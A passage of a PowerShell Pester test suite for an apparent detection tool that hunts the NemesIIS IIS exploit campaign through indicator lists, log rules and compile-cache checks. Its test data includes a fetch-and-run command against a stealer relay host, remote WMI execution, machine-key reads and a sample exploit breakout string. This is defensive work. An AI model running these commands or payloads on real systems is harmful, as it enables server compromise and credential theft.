            @{ Hex = '201D'; Prop = 'HasUnicodeQuote' }
            @{ Hex = 'FF02'; Prop = 'HasUnicodeQuote' }
            @{ Hex = '2028'; Prop = 'HasUnicodeLineSep' }
            @{ Hex = '2029'; Prop = 'HasUnicodeLineSep' }
            @{ Hex = '0085'; Prop = 'HasUnicodeLineSep' }
        ) {
            $m = Get-Mojibake ([Convert]::ToInt32($Hex, 16))
            "2026-12-12 10:00:00 10.0.0.5 GET /a${m}b.aspx - 80" | Should -Match $QuoteRx
            (Get-UrlFeatures "/a${m}b.aspx" '').$Prop | Should -BeTrue
        }
        # Not the en dash: its garbled form ends in Windows-1252 0x93, which is a real U+201C and stays a match on purpose.
        It 'ignores mojibake of ordinary punctuation (apostrophe, ellipsis)' {
            foreach ($cp in 0x2019, 0x2026) {
                $m = Get-Mojibake $cp
                "2026-12-12 10:00:00 10.0.0.5 GET /a${m}b.aspx - 80" | Should -Not -Match $QuoteRx
                $f = Get-UrlFeatures "/a${m}b.aspx" ''
                $f.HasUnicodeQuote   | Should -BeFalse
                $f.HasUnicodeLineSep | Should -BeFalse
            }
        }
        It 'leaves mojibake quotes in the query string to the behavioural rules' {
            $m = Get-Mojibake 0x201C
            "2026-12-12 10:00:00 10.0.0.5 GET /search.aspx q=${m}x - 80" | Should -Not -Match $QuoteRx
        }
    }

    Context 'Microsoft Defender threat names (NEM-AV-001)' {
        It 'rates <Name> as <Sev>' -ForEach @(
            @{ Name = 'Exploit:Script/IISNemes.A!gen';            Sev = 'High';   Label = 'CVE-2026-142748' }
            @{ Name = 'Exploit:Script/IISNemes.BD';               Sev = 'High';   Label = 'CVE-2026-142748' }
            @{ Name = 'Behavior:Win32/SuspSharePointInstance.G';  Sev = 'High';   Label = 'CVE-2026-142748' }
            @{ Name = 'Behavior:Win32/SharePointLoadShell.G';     Sev = 'High';   Label = 'CVE-2026-142748' }
            @{ Name = 'Exploit:Win32/IISMemLeak.BT';              Sev = 'Medium'; Label = 'CVE-2026-105519' }
            @{ Name = 'Exploit:Script/IISLeak.A';                 Sev = 'Medium'; Label = 'CVE-2026-105519' }
            @{ Name = 'Backdoor:MSIL/SuspIISModule.G!gen';        Sev = 'High';   Label = 'IIS module' }
            @{ Name = 'Backdoor:MSIL/OWAStealer.B';               Sev = 'High';   Label = 'IIS module' }
            @{ Name = 'Behavior:Win32/SuspGacInstall.B';          Sev = 'High';   Label = 'IIS module' }
            @{ Name = 'Backdoor:MSIL/GodZillaMod.A';              Sev = 'High';   Label = 'web shell' }
            @{ Name = 'Trojan:Win32/WebShellTerminal';            Sev = 'High';   Label = 'web shell' }
            @{ Name = 'Backdoor:MSIL/Godzela';                    Sev = 'High';   Label = 'web shell' }
        ) {
            $r = Get-DefenderNameRating $Name
            $r.Sev   | Should -Be $Sev
            $r.Label | Should -Match ([regex]::Escape($Label))
        }
        It 'keeps other names Medium without a label: <Name>' -ForEach @(
            @{ Name = 'Trojan:Win32/Wacatac.B!ml' }
            @{ Name = 'Backdoor:MSIL/GodzelaX' }
            @{ Name = '' }
        ) {
            $r = Get-DefenderNameRating $Name
            $r.Sev   | Should -Be 'Medium'
            $r.Label | Should -BeNullOrEmpty
        }
    }
}

Describe '2.3.0 vendor batch: Elastic, Lupovis, Acronis TRU, Cynet, Kaseya' {
    Context '#5 first-hand network indicators and hashes' {
        It 'lists the new IPs' {
            foreach ($ip in '186.240.199.73', '69.48.229.90', '149.104.111.81', '179.43.140.215', '172.245.80.44', '141.95.72.59', '15.235.234.199', '38.76.210.37') {
                $IocIPs | Should -Contain $ip
            }
        }
        It 'lists the new hosts by exact name' {
            foreach ($d in 'openclowrestui.com', 'localaiphotoshop.com', 'near-copper-alligator.myfilebase.com', 'docushare.b-cdn.net', 'greedycat.oss-cn-hongkong.aliyuncs.com', 'downlsrv.com') {
                $IocDomains | Should -Contain $d
            }
        }
        It 'lists the new SHA-256 hashes' {
            foreach ($h in '42f6ad2519861fa5a4b95ec8bebc6f37c600c6f68acccb1410e0becf990603c7', '874821f875cd379afcc8a041aeae03233b1ca38e70ce813f1695253ba9ba3235',
                'd5046cdc58e9defb778d7c2eda85fcabf03d50dfd8f9cefb3b1f5b03fe1718ec', 'd68da6f6700869d5bae41a9df9eb88ae2c6d58fa3ca57f527e7d3ee9e8f83bc8',
                '2f87b0754e7e7dae88e753e29a890d65f0c3edcb6fe688fc97fd8237afb71495', '69c51deecd92d7b1be6436d8fd81c49a6e6a6e4298210cf1dd13331647eb63b1',
                '359da271d6edf327c626a7048780f8eaa30f4df0564da5d905686b8b4afe4d64', '9f43186ff13c5ff299c1b52b7ba1bfb82f7a48c7cd9620c9d66a58b99a565363',
                '10c58333f032cb49dc5762472184b66505cc975b1897056dd27f07eb2d294b2c', 'f93c03e96ae19053fd74d169acc4785889d361942afb0dea11de94ae26872476',
                '87c3415fb09ef45b154ec20a18abdb8a7ee1918ae83f0c9670f5040355bc6429', '2ce7cee27db44244b8c782f6873eecf1027600c5862946ef93a8243f15abd527',
                '257d7f44fca6e5b99af399ad4640d3f6eabcbcd3313cafde6ea5bc5d4daf2d90', '78fad8d511290c6a6dfdb94d15e3d7e558b4eeaaf3ad373c4df2d9cb8ae3f9a5',
                'c1a5c7c09fd05faa94973c9015c195a629c05c9525621826978274c9c210ad0c', 'd9fff802b2390e45d803a770a2264a0544945ada52fd0203ef5d55c4ef39a0bc',
                '54d64779b155cfc8a972ce4ffa35174e48790ada4f862a39aaef402e3b917009', 'f7ad94dd80c54168eb486024dd143143543c0e930e4d6789d37b49c3d4088579',
                '70845295fef0c8939d1e3ee5700558f5a941b4fb680a1b899063cb0a26904f64', 'f83560719a0054cb9911811372d0fcb2d8b3704d30c5503cd0aeeccda3dc6b4b',
                'd2fcf28897ddc2137141d838b734664ff7592e03fcd467a433a51cb4976b4fb1', '27b17a1ebe7ce651ece0cb3a4992c8e696e0d83703613adb97f9b1446bd65768') {
                $IocHashes.ContainsKey($h) | Should -BeTrue
            }
        }
        It 'leaves out public tools, a possibly legitimate driver, a public pool and a likely compromised site' {
            foreach ($h in 'b42cb4f7c7f085403e2e4fa58df1f5e781807bc13021ea982ba0ecea3e97352f', '0f56c703e9b7ddeb90646927bac05a5c6d95308c8e13b88e5d4f4b572423e036',
                '94795fd89366e01bd6ce6471ff27c3782e2e16377a848426cf0b2e6baee9449b', '5ab36c116767eaae53a466fbc2dae7cfd608ed77721f65e83312037fbd57c946') {
                $IocHashes.ContainsKey($h) | Should -BeFalse
            }
            $IocDomains | Should -Not -Contain 'xmr-eu1.nanopool.org'
            $IocDomains | Should -Not -Contain 'foxxdentalpbx.mtechli.com'
        }
    }

    Context '#6 nms / nc.ps1 cloud-credential stealer (Sophos, Acronis TRU, Kaseya)' {
        It 'rates the relay hosts High by exact name' {
            foreach ($u in 'iex((iwr -usebasicparsing https://relay.coral-86.eu.org/nc.ps1).content)', 'https://nemesis-relay.coral-86-2.workers.dev/nc.ps1', 'https://nemesis-relay.infraestrutura-dab.workers.dev/nc.ps1') {
                $u | Should -Match $DomainRegex
                (Get-NetIocRating $u).Severity | Should -Be 'High'
            }
        }
        It 'never lists a shared parent domain' {
            foreach ($d in 'workers.dev', 'eu.org', 'myfilebase.com', 'b-cdn.net', 'aliyuncs.com') { $IocDomains | Should -Not -Contain $d }
            'https://some-app.workers.dev/index.js' | Should -Not -Match $DomainRegex
        }
        It 'finds the stealer in <Text>' -ForEach @(
            @{ Text = 'powershell -ep bypass -File C:\Windows\Temp\nemesis_collect.ps1' }
            @{ Text = 'type %TEMP%\nemesis_part_03.txt' }
            @{ Text = '$env:NEM_C2 = "https://x"' }
            @{ Text = 'echo nms-6f2a91c4' }
            @{ Text = 'rundll32 C:\Windows\Temp\ps_7194d050.dat,PsRun' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'knows the stealer files in Temp: <Name>' -ForEach @(
            @{ Name = 'nemesis_part_03.txt' }; @{ Name = 'nemesis_collect.ps1' }; @{ Name = 'ps_7194d050.dat' }
        ) {
            $Name | Should -Match $TempNameRegex
        }
    }

    Context '#7 names, paths and markers' {
        It 'rates scheduled task <Name> as <Sev>' -ForEach @(
            @{ Name = 'WinHostUpdate'; Sev = 'High' }; @{ Name = 'WinHostBoot'; Sev = 'High' }
            @{ Name = 'ZV7HqjIjz5'; Sev = 'High' };    @{ Name = 'ZV7HqjIjz5Svc'; Sev = 'High' }
            @{ Name = 'npp_1773'; Sev = 'High' };      @{ Name = 'npp_1773m'; Sev = 'High' }
            @{ Name = 'WinComponent'; Sev = 'High' };  @{ Name = 'WinWatchdog'; Sev = 'High' }
            @{ Name = 'MicrosoftEdgeUpdateTask1a2b'; Sev = 'High' }
            @{ Name = 'WindowsTask'; Sev = 'Medium' }
        ) {
            Get-IocTaskSeverity $Name | Should -Be $Sev
        }
        It 'ignores ordinary task <Name>' -ForEach @(
            @{ Name = 'MicrosoftEdgeUpdateTaskMachineCore' }; @{ Name = 'npp_' }; @{ Name = 'npp_updater' }; @{ Name = 'WinHost' }; @{ Name = 'Notepad++ update' }
        ) {
            Get-IocTaskSeverity $Name | Should -BeNullOrEmpty
        }
        It 'knows the Run values WinHost (Elastic) and suFvKXWtWck (Acronis TRU)' {
            $RunKeyIocNames | Should -Contain 'WinHost'
            $RunKeyIocNames | Should -Contain 'suFvKXWtWck'
        }
        It 'flags web shell name <Name>' -ForEach @(
            @{ Name = 'settings_prod_7f3a.aspx' }; @{ Name = 'nxw3b.aspx' }; @{ Name = 'inject_memshell.aspx' }; @{ Name = 'win_upd.aspx' }
            @{ Name = 'w1a2b3c4d.aspx' }; @{ Name = '_vti_a1b2c3.aspx' }; @{ Name = 'svc_a1B2c3.aspx' }
        ) {
            $Name | Should -Match $WebShellNameRx
        }
        It 'leaves ordinary page <Name> alone' -ForEach @(
            @{ Name = 'settings.aspx' }; @{ Name = 'settings_prod.aspx' }; @{ Name = 'win_update.aspx' }; @{ Name = 'default.aspx' }; @{ Name = 'xnxw3b.aspx' }
        ) {
            $Name | Should -Not -Match $WebShellNameRx
        }
        It 'finds a request to the same web shell names in the IIS log' {
            '2026-12-11 10:00:00 10.0.0.5 GET /nxw3b.aspx - 443 - 1.2.3.4 - 200' | Should -Match $LogPatterns['Web shell request'].Rx
            '2026-12-11 10:00:00 10.0.0.5 POST /aspnet_client/settings_prod_a1.aspx - 443 - 1.2.3.4 - 200' | Should -Match $LogPatterns['Web shell request'].Rx
            '2026-12-11 10:00:00 10.0.0.5 GET /xnxw3b.aspx - 443 - 1.2.3.4 - 200' | Should -Not -Match $LogPatterns['Web shell request'].Rx
        }
        It 'treats ARTEX-FLEET status lines as ARTEX markers (Cynet): <Cmd>' -ForEach @(
            @{ Cmd = 'cmd /c echo ARTEX-FLEET-DL|ok' }; @{ Cmd = 'echo ARTEX-FLEET-PROC|NOT_FOUND' }
        ) {
            (Get-CommandRuleMatch $Cmd $true).RuleId | Should -Be 'NEM-ARTEX-001'
        }
        It 'does not treat the words "ARTEX fleet" as a marker' {
            Get-CommandRuleMatch 'notepad "ARTEX fleet notes.txt"' $true | Should -BeNullOrEmpty
        }
        It 'finds marker <Text>' -ForEach @(
            @{ Text = 'cmd /c echo NMSXMARK' }
            @{ Text = 'cmd /c "set __NEM_1=1"' }
            @{ Text = 'echo __NO_WEBCONFIG__' }
            @{ Text = 'powershell -c "[System.Web.Configuration.WebConfigurationManager]::GetSection(\"system.web/machineKey\")"' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'counts GetSection("system.web/machineKey") as machine-key theft' {
            'WebConfigurationManager.GetSection("system.web/machineKey")' | Should -Match $Harvest['ASP.NET machine keys']
        }
        It 'matches the iis-scan/1.0 User-Agent (Lupovis) as a scanner tool' {
            'iis-scan/1.0' | Should -Match $ScannerUaRx
            'Mozilla/5.0 (Windows NT 10.0)' | Should -Not -Match $ScannerUaRx
        }
        It 'rates the set /a math check High only from the web server' {
            'cmd /c set /a 1234+5678' | Should -Match $Harvest['Execution check (set /a)']
            'cmd /c set /a counter+1' | Should -Not -Match $Harvest['Execution check (set /a)']
            Get-HarvestSeverity 'Execution check (set /a)' $true  | Should -Be 'High'
            Get-HarvestSeverity 'Execution check (set /a)' $false | Should -Be 'Info'
        }
    }

    Context '#16 activity started outside w3wp.exe (Lupovis, Elastic)' {
        It 'finds <Text>' -ForEach @(
            @{ Text = 'wmic process call create "C:\ProgramData\x.exe"' }
            @{ Text = 'wmic /node:10.0.0.5 process call create "cmd /c whoami"' }
            @{ Text = 'powershell -nop -ep bypass -c "([wmiclass]''Win32_Process'').Create(''C:\x.exe'')"' }
            @{ Text = 'cmd /c netsh winhttp show proxy' }
            @{ Text = 'robocopy "\\fs01\Company" NULL /L /S /NJH /NDL /NFL /NC /BYTES /R:0 /W:0' }
            @{ Text = 'fsutil file createnew C:\Windows\Temp\t40.bin 41943040' }
        ) {
            $Text | Should -Match $Harvest['Remote execution and egress checks']
        }
        It 'leaves everyday commands alone: <Text>' -ForEach @(
            @{ Text = 'wmic process list brief' }; @{ Text = 'netsh winhttp set proxy proxy01:8080' }
            @{ Text = 'robocopy C:\data D:\backup /MIR' }; @{ Text = 'fsutil fsinfo drives' }
        ) {
            $Text | Should -Not -Match $Harvest['Remote execution and egress checks']
        }
        It 'rates them Medium, or High when the web server started them' {
            Get-HarvestSeverity 'Remote execution and egress checks' $false | Should -Be 'Medium'
            Get-HarvestSeverity 'Remote execution and egress checks' $true  | Should -Be 'High'
        }
        It 'rates an indicator command High whatever started it' {
            Get-WebChildSeverity 'C:\ProgramData\MSAgent\pl\npp_ab12c\notepad++.exe' 'notepad++.exe C:\Windows\Temp\nemesis_collect.ps1' | Should -Be 'High'
        }
    }
}

Describe '2.3.1 Arctic Wolf indicators and log-rule fixes' {
    Context 'Arctic Wolf first-hand network indicators and hashes' {
        It 'lists the exploitation sources and the stage 1 host' {
            foreach ($ip in '211.167.38.218', '211.167.38.226', '130.94.37.220') { $IocIPs | Should -Contain $ip }
        }
        It 'leaves out addresses no vendor gives a role, shared Cloudflare addresses and abused public services' {
            # 186.190.215.154 was here until 2.11.0: eSentire and F6 now call it an exploit source
            $IocIPs | Should -Contain '186.190.215.154'
            # Darktrace (two), eSentire's advisory and LevelBlue: listed there without saying what the address did
            foreach ($ip in '2.57.122.12', '205.172.58.170', '38.91.106.5', '45.79.190.212') { $IocIPs | Should -Not -Contain $ip }
            foreach ($ip in '172.64.80.1', '172.67.170.157') { $IocIPs | Should -Not -Contain $ip }
            foreach ($d in 'webhook.site', 'ntfy.sh') { $IocDomains | Should -Not -Contain $d }
        }
        It 'lists the TdAgent loader, backdoor and marker-file hashes' {
            foreach ($h in '241e5259ce7f12e1b92d8cd6c60496ddd027bbb089955830415a561a1bb1119f', '358484b3cd2d1c737197a8ece8b174d0c4a981154a95dc81aaead02e50c0a5c3',
                'a7ec1c094397b6c44e12d282254efd2c9e887cc3152a6ff22fd26c252db9b98c', '405b5839743f27d94390017b9c049eb370338f44cf4dc170a717a2d7d5aaa306',
                '9546cd1caad69b97165ff260f7b779deb39a2834f73bf689e197c4a5b9a2ba85') {
                $IocHashes.ContainsKey($h) | Should -BeTrue
            }
        }
        It 'credits Arctic Wolf in the catalogue' {
            $cat = Get-Content -Raw (Join-Path $PSScriptRoot '..\data\indicators.json') | ConvertFrom-Json
            foreach ($v in '211.167.38.218', '130.94.37.220', '241e5259ce7f12e1b92d8cd6c60496ddd027bbb089955830415a561a1bb1119f', 'WinNetCacheSvc', 'X-VulTriggered') {
                @($cat | Where-Object value -eq $v | Where-Object source_name -eq 'Arctic Wolf').Count | Should -Be 1
            }
        }
    }

    Context 'TdAgent backdoor on the host' {
        It 'rates the TdAgent task <Name> High' -ForEach @(@{ Name = 'WinNetCacheSvc' }, @{ Name = 'WinNetCacheSvcBoot' }) {
            Get-IocTaskSeverity $Name | Should -Be 'High'
        }
        It 'does not rate a similar task name' {
            Get-IocTaskSeverity 'WinNetCache' | Should -BeNullOrEmpty
        }
        It 'knows the TdAgent Run value' {
            $RunKeyIocNames | Should -Contain 'WinNetCacheSvc'
        }
        It 'knows the TdAgent files in Temp: <Name> is <Hit>' -ForEach @(
            @{ Name = 'nwt.exe'; Hit = $true }; @{ Name = 'tdup_trace.log'; Hit = $true }
            @{ Name = '.X83d322-u'; Hit = $true }; @{ Name = '.X19841f-u'; Hit = $true }
            @{ Name = 'nwt.exe.bak'; Hit = $false }; @{ Name = '.Xzz-u'; Hit = $false }
        ) {
            $Name -match $TempNameRegex | Should -Be $Hit
        }
        It 'finds the loader in <Text>' -ForEach @(
            @{ Text = 'powershell -c iwr http://x/nw2.exe -OutFile $env:TEMP\a.exe' }
            @{ Text = 'C:\ProgramData\nwt.exe --bypass' }
            @{ Text = 'powershell -File C:\Users\Public\7d7f94ffc8.ps1' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'recognises a ransomware extension: <Name> is <Hit>' -ForEach @(
            @{ Name = 'orders.mdf.sorry'; Hit = $true }; @{ Name = 'report.docx.tmpab'; Hit = $true }
            @{ Name = 'orders.mdf.wxx'; Hit = $true }; @{ Name = 'sorry.txt'; Hit = $false }; @{ Name = 'x.tmpabc'; Hit = $false }
        ) {
            $Name -match $RansomExtRx | Should -Be $Hit
        }
    }

    Context 'web shells, probe paths and exploit headers' {
        It 'rates the written web shells by exact name: <Name> is <Hit>' -ForEach @(
            @{ Name = 'resp1a2b3.aspx'; Hit = $true }; @{ Name = 'nms_k7p.aspx'; Hit = $true }
            @{ Name = 'resp1a2b4.aspx'; Hit = $false }; @{ Name = 'ant.aspx'; Hit = $false }
        ) {
            $Name -match $WebShellNameRx | Should -Be $Hit
        }
        It 'reports requests for the written web shells High' {
            '2026-12-09 10:00:00 10.0.0.5 GET /uploads/nms_k7p.aspx - 443 - 1.2.3.4 - 200' | Should -Match $LogPatterns['Web shell request'].Rx
        }
        It 'treats ant.aspx (reported, one vendor) as Medium: <Text> is <Hit>' -ForEach @(
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 POST /ant.aspx - 80 - 1.2.3.4 - 200'; Hit = $true }
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 GET /plant.aspx - 80 - 1.2.3.4 - 200'; Hit = $false }
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 GET /antenna.aspx - 80 - 1.2.3.4 - 200'; Hit = $false }
        ) {
            $p = $LogPatterns['Reported web shell request (single vendor)']
            $p.Sev | Should -Be 'Medium'
            $Text -match $p.Rx | Should -Be $Hit
            'ant.aspx' | Should -Match $ReportedShellNameRx
            'plant.aspx' | Should -Not -Match $ReportedShellNameRx
        }
        It 'reports the exploit probe path <Path>' -ForEach @(
            @{ Path = '/nemesiis-probe.aspx' }; @{ Path = '/NonexistantProbe.aspx.js' }; @{ Path = '/Probe.ashx' }; @{ Path = '/iisstart.htm.js' }
        ) {
            $p = $LogPatterns['Exploit probe path (Arctic Wolf)']
            $p.Sev | Should -Be 'Medium'
            "2026-12-09 10:00:00 10.0.0.5 GET $Path - 80 - 1.2.3.4 - 404" | Should -Match $p.Rx
        }
        It 'leaves the normal IIS start page alone' {
            '2026-12-09 10:00:00 10.0.0.5 GET /iisstart.htm - 80 - 1.2.3.4 - 200' | Should -Not -Match $LogPatterns['Exploit probe path (Arctic Wolf)'].Rx
        }
        It 'reports the public PoC markers in a URL: <Text>' -ForEach @(
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 GET /x/r.Headers(%22X-VulTriggered%22)=%22True%22/default.aspx - 80 - 1.2.3.4 - 500' }
            @{ Text = '2026-12-09 10:00:00 10.0.0.5 GET /x/AddHeader(%22X-Marker%22,%22hackedhacked%22)/default.aspx - 80 - 1.2.3.4 - 500' }
        ) {
            $p = $LogPatterns['Public PoC marker in the URL']
            $p.Sev | Should -Be 'Medium'
            $Text | Should -Match $p.Rx
            $Text | Should -Match $ExploitRx
        }
        It 'reads the Arctic Wolf exploit headers when the site logs them' {
            foreach ($h in 'sc(x-vultriggered)', 'x-proof', 'sc(x-proof)', 'x-whoami', 'sc(x-whoami)', 'x-out', 'sc(x-out)') { $ImplantHeaderFields | Should -Contain $h }
        }
        It 'leaves out X-Rid, a request-id name applications use' {
            $ImplantHeaderFields | Should -Not -Contain 'x-rid'
        }
    }

    Context 'log rules from a community query, checked against Arctic Wolf' {
        It 'finds VB source in the URL: <Text>' -ForEach @(
            @{ Text = 'GET /x/HttpContext.Current.Request.Headers/a.aspx - 80' }
            @{ Text = 'GET /x/R(__ctrl)/a.aspx - 80' }
        ) {
            $Text | Should -Match $LogPatterns['VB source in the URL'].Rx
        }
        It 'finds any VB directive in the URL: <Text> is <Hit>' -ForEach @(
            @{ Text = 'GET /a/%23If%20X=1/b 200'; Hit = $true }
            @{ Text = 'GET /a/%23End%20If/b 200'; Hit = $true }
            @{ Text = 'GET /a/#EndIf/b 200'; Hit = $true }
            @{ Text = 'GET /a/%23ExternalSource(%22x%22,1)/b 200'; Hit = $true }
            @{ Text = 'GET /a/#Const+P=1/b 200'; Hit = $true }
            @{ Text = 'GET /a/%23Iframe/b 200'; Hit = $false }
            @{ Text = 'GET /search.aspx q=%23Ifs 200'; Hit = $false }
        ) {
            $p = $LogPatterns['VB conditional compile in the URL']
            $p.Sev | Should -Be 'Medium'
            $Text -match $p.Rx | Should -Be $Hit
        }
        It 'reads a VB type suffix in the /:..,1) prefix: <Line>' -ForEach @(
            @{ Line = '2026-12-12 10:00:00 10.0.0.5 GET /:?,1S)/x - 443' }
            @{ Line = '2026-12-12 10:00:00 10.0.0.5 GET /:?,12L)/x - 443' }
            @{ Line = '2026-12-12 10:00:00 10.0.0.5 GET /:?,1US)/x - 443' }
        ) {
            $Line | Should -Match $QuoteRx
        }
        It 'reports a WinSxS or aspnet_webadmin path: <Text>' -ForEach @(
            @{ Text = 'GET /x/Windows/WinSxS/amd64_aspnet_webadmin_b03f/logon.aspx - 80' }
            @{ Text = 'GET /..%5cWindows%5cWinSxS%5cx%5chandler.ashx - 80' }
            @{ Text = 'GET /WinSxS/x/default.aspx - 80' }
        ) {
            $p = $LogPatterns['WinSxS or aspnet_webadmin path (public PoC)']
            $p.Sev | Should -Be 'Medium'
            $Text | Should -Match $p.Rx
            $Text | Should -Match $ExploitRx
        }
        It 'reports three dots before a backslash: <Text>' -ForEach @(
            @{ Text = 'GET /...\x.aspx - 80' }; @{ Text = 'GET /...%5cx.aspx - 80' }
        ) {
            $Text | Should -Match $LogPatterns['"..." path segment (3+ dots)'].Rx
        }
    }
}

Describe '2.4.0 finding NemesIIS evidence: compile cache, 4663, HTTPERR and archives, 1316' {
    BeforeAll {
        $script:Q = [string][char]0x201C; $script:LS = [string][char]0x2028
        # Generated VB source with the published breakout (Huntress YARA rule NemesIIS_VB_CodeDOM_Breakout), marker changed.
        $script:BreakoutVb = "#ExternalSource(`"C:\Windows\WinSxS\amd64_aspnet_webadmin_b03f\default.aspx`",1)`r`n" +
            "Dim x = ${Q}a${Q},1)${LS}#If P=0`r`nEnd Sub`r`nShared Sub New`r`nDim r=HttpContext.Current.Response`r`n" +
            "r.Headers(${Q}X-Other${Q})=${Q}1${Q}`r`nr.End`r`nEnd Sub`r`nSub R(__ctrl)`r`n#Const P=1`r`n#EndIf"
    }

    Context '#8 exploit structure in the ASP.NET compile cache (Huntress, Elastic)' {
        It 'finds the breakout in generated VB source (<Enc>)' -ForEach @(@{ Enc = 'UTF8' }, @{ Enc = 'Unicode' }) {
            Test-BreakoutSource ([Text.Encoding]::$Enc.GetBytes($BreakoutVb)) | Should -BeTrue
        }
        It 'needs the line separator, a curly quote and two repair statements: <Case>' -ForEach @(
            @{ Case = 'no line separator'; Text = { $BreakoutVb.Replace($LS, ' ') } }
            @{ Case = 'no curly quote'; Text = { $BreakoutVb.Replace($Q, '"') } }
            @{ Case = 'one repair statement'; Text = { $BreakoutVb.Replace('#If P=0', '').Replace('Sub R(__ctrl)', '').Replace('#Const P=1', '') } }
            @{ Case = 'no carrier'; Text = { $BreakoutVb.Replace('Windows\WinSxS\', 'inetpub\') } }
        ) {
            Test-BreakoutSource ([Text.Encoding]::UTF8.GetBytes((& $Text))) | Should -BeFalse
        }
        It 'leaves ordinary generated source alone' {
            $vb = "#ExternalSource(`"C:\inetpub\wwwroot\default.aspx`",12)`r`nPublic Class default_aspx`r`nEnd Class"
            Test-BreakoutSource ([Text.Encoding]::UTF8.GetBytes($vb)) | Should -BeFalse
        }
        It 'finds the breakout in the virtualPath of a .compiled record: <Case>' -ForEach @(
            @{ Case = 'XML-escaped quote'; Vp = "/x/:&quot;,1)$([char]0x2028)Shared Sub New:HttpContext.Current.Response.Write(1)"; Api = 'HTTP response API' }
            @{ Case = 'curly quote, type suffix'; Vp = "/x/:$([char]0x201D),1S)$([char]0x2028)$([char]0x2028)Shared Sub New:Environment.MachineName"; Api = 'Environment.MachineName' }
            @{ Case = 'escaped line feed'; Vp = '/x/:&quot;,1)&#xA;Process.Start(1)'; Api = 'Process.Start' }
        ) {
            $xml = "<?xml version=`"1.0`" encoding=`"utf-8`"?>`r`n<preserve resultType=`"3`" virtualPath=`"$Vp`" hash=`"1`" assembly=`"App_Web_default.aspx.1d048950.bdd2djhb`" />"
            $r = @(Get-CompiledBreakout $xml)
            $r[0] | Should -Be 'VB directive closure and line break in virtualPath'
            $r | Should -Contain $Api
        }
        It 'leaves an ordinary .compiled record alone' {
            Get-CompiledBreakout '<preserve resultType="3" virtualPath="/shop/default.aspx" hash="1" assembly="App_Web_x" />' | Should -BeNullOrEmpty
            Get-CompiledBreakout '<preserve resultType="3" virtualPath="/a/&quot;,1)/b.aspx" hash="1" />' | Should -BeNullOrEmpty
        }
        It 'reads a custom compilation tempDirectory from config files' {
            $a = Join-Path $TestDrive 'a.config'; $b = Join-Path $TestDrive 'b.config'
            Set-Content -LiteralPath $a -Value '<configuration><system.web><compilation debug="false" tempDirectory="D:\SiteCache" /></system.web></configuration>'
            Set-Content -LiteralPath $b -Value '<configuration><system.web><compilation tempDirectory="%SystemDrive%\AspCache"></compilation></system.web></configuration>'
            $r = @(Get-CompilationTempDirs @($a, $b, (Join-Path $TestDrive 'missing.config')))
            $r | Should -Contain 'D:\SiteCache'
            $r | Should -Contain "$env:SystemDrive\AspCache"
            $r.Count | Should -Be 2
        }
    }

    Context '#10 file and registry auditing, event 4663 (Huntress)' {
        BeforeAll {
            $script:W3wp = 'C:\Windows\System32\inetsrv\w3wp.exe'
            $script:Vbc = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe'
            $script:Tmp = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\1a2b3c4d\5e6f7a8b'
        }
        It 'sees the carrier read' {
            Test-CarrierRead4663 @{ ProcessName = $W3wp; ObjectName = 'C:\Windows\WinSxS\amd64_aspnet_webadmin_b03f5f7f11d50a3a\default.aspx'; AccessList = '%%4416' } | Should -BeTrue
            Test-CarrierRead4663 @{ ProcessName = 'C:\Windows\explorer.exe'; ObjectName = 'C:\Windows\WinSxS\amd64_aspnet_webadmin_b03f5f7f11d50a3a\default.aspx'; AccessList = '%%4416' } | Should -BeFalse
        }
        It 'sees a compiler write: <Case> is <Hit>' -ForEach @(
            @{ Case = 'vbc writes App_Web dll'; P = 'vbc'; O = 'App_Web_default.aspx.1d048950.bdd2djhb.dll'; A = '%%4417'; Hit = $true }
            @{ Case = 'w3wp writes .vb'; P = 'w3wp'; O = 'App_Web_x.0.vb'; A = '%%4418'; Hit = $true }
            @{ Case = 'w3wp writes .cmdline'; P = 'w3wp'; O = 'abc.cmdline'; A = '%%4417'; Hit = $true }
            @{ Case = 'a read'; P = 'vbc'; O = 'App_Web_x.dll'; A = '%%4416'; Hit = $false }
            @{ Case = 'another process'; P = 'notepad'; O = 'App_Web_x.dll'; A = '%%4417'; Hit = $false }
        ) {
            $proc = @{ vbc = $Vbc; w3wp = $W3wp; notepad = 'C:\Windows\notepad.exe' }[$P]
            Test-CodegenWrite4663 @{ ProcessName = $proc; ObjectName = "$Tmp\$O"; AccessList = $A } | Should -Be $Hit
        }
        It 'does not count a write outside the compile cache' {
            Test-CodegenWrite4663 @{ ProcessName = $W3wp; ObjectName = 'C:\inetpub\wwwroot\App_Web_x.dll'; AccessList = '%%4417' } | Should -BeFalse
        }
        # Registry 4663 events write %%4432 (Query key value) and %%4435 (Enumerate sub-keys); %%4416/%%4419 are the file codes.
        It 'sees a machine-key registry read by reg.exe or PowerShell: <Case> is <Hit>' -ForEach @(
            @{ Case = 'reg.exe query value'; P = 'C:\Windows\System32\reg.exe'; T = 'Key'; A = '%%4432'; Hit = $true }
            @{ Case = 'PowerShell enumerate sub-keys'; P = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; T = 'Key'; A = '%%4435'; Hit = $true }
            @{ Case = 'pwsh, both rights'; P = 'C:\Program Files\PowerShell\7\pwsh.exe'; T = 'Key'; A = "%%4432`n`t`t`t`t%%4435"; Hit = $true }
            @{ Case = 'file code 4416 on a key'; P = 'C:\Windows\System32\reg.exe'; T = 'Key'; A = '%%4416'; Hit = $false }
            @{ Case = 'file code 4419 on a key'; P = 'C:\Windows\System32\reg.exe'; T = 'Key'; A = '%%4419'; Hit = $false }
            @{ Case = 'w3wp reads its own keys'; P = 'C:\Windows\System32\inetsrv\w3wp.exe'; T = 'Key'; A = '%%4432'; Hit = $false }
            @{ Case = 'a file, not a key'; P = 'C:\Windows\System32\reg.exe'; T = 'File'; A = '%%4432'; Hit = $false }
        ) {
